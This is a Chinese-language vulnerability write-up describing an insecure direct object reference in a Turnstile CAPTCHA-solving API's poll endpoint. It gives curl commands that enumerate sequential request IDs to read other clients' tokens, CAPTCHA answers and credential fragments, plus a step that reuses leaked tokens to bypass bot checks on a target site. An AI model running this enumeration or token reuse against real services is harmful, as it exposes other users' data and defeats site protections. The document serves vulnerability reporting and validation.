# Turnstile 求解池 /api/turnstile/poll 越权读取他人求解结果（IDOR）

## 指纹
目标把「服务端代解 Cloudflare Turnstile」做成了公开 HTTP API，典型两段式：

- `POST /api/turnstile/request`  body `{"sitekey":"<SITEKEY>","source":"<action>"}` → `{"ok":true,"request_id":"84453153412"}`
- `GET  /api/turnstile/poll?source=<action>&id=<request_id>` → `{"ok":true,"status":"ready","token":"1.Hka2..."}`

request_id 是短数字（本例 11 位），服务端仅按 id 取结果，不做归属/会话校验。

## 前置
- 无需账号、Cookie、Token。
- 一个可用 sitekey 即可（从任意使用该求解池的站点前端 `data-sitekey` 取，例如与主站共用同一 Turnstile sitekey 的镜像/白标站）。
- 本机有系统代理时必须 `--noproxy '*'`；否则代理页/挑战页会造出假 200 或假空响应。

## 复现步骤
0) 建对照（各发一次，记录自己的 id 与 token 前缀）：
```bash
curl -sS --noproxy '*' -X POST https://<SOLVER>/api/turnstile/request \
  -H 'Content-Type: application/json' \
  -d '{"sitekey":"<SITEKEY>","source":"auth"}'
curl -sS --noproxy '*' 'https://<SOLVER>/api/turnstile/poll?source=auth&id=<自己的id>'
```

1) 不建任务，直接 poll 相邻/递增 id：
```bash
for i in $(seq 84453153413 84453153430); do
  curl -sS --noproxy '*' "https://<SOLVER>/api/turnstile/poll?source=auth&id=$i"; echo
done
```

2) 成立判据（需同时满足）：
- 未创建过的 id 返回 `status=ready` 且带内容：他人 Turnstile token（形如 `1.Ygxc...`）、点击类验证码答案（`click:2/4/5/6/9`）、或含凭据字段的 JWT/串（`P1_eyJ0eXAiOiJKV1Qi...`）；
- 同一 id 重复请求返回完全相同值 ⇒ 已存储结果，不是随机伪造；
- 自己的 id 与相邻 id 的 token 前缀明显不同（`1.Hka2...` vs `1.Ygxc...`）；
- id 空间增长速率远大于自己请求数（本例 ~250/s），说明相邻 id 属其他客户端/租户；
- 把 source 参数换成任意值，结果不变 ⇒ source 未参与归属校验。

3) 利用：泄漏的 token 若与目标主站同 sitekey，可直接填入主站表单的 `cf-turnstile-response`。token 单次有效、短时效，取到后立刻用。

## 失败 / 常见误判
- `source` 与前端 `data-action` 不一致 → poll 一直非 ready。
- 取的 id 太旧已被清理 → status 非 ready / 空。
- 走代理拿到统一错误页却被当成有效 JSON（假阳性）；或代理改写导致全 404（假阴性）。
- 只看到「自己任务的 token」不算漏洞，必须证明「未创建的 id 也能读到内容」。
- 定级：泄漏的是人机校验产物/他人验证码答案，通常不直接等于账号接管；若池内混入 JWT/凭据片段，需单独评估。
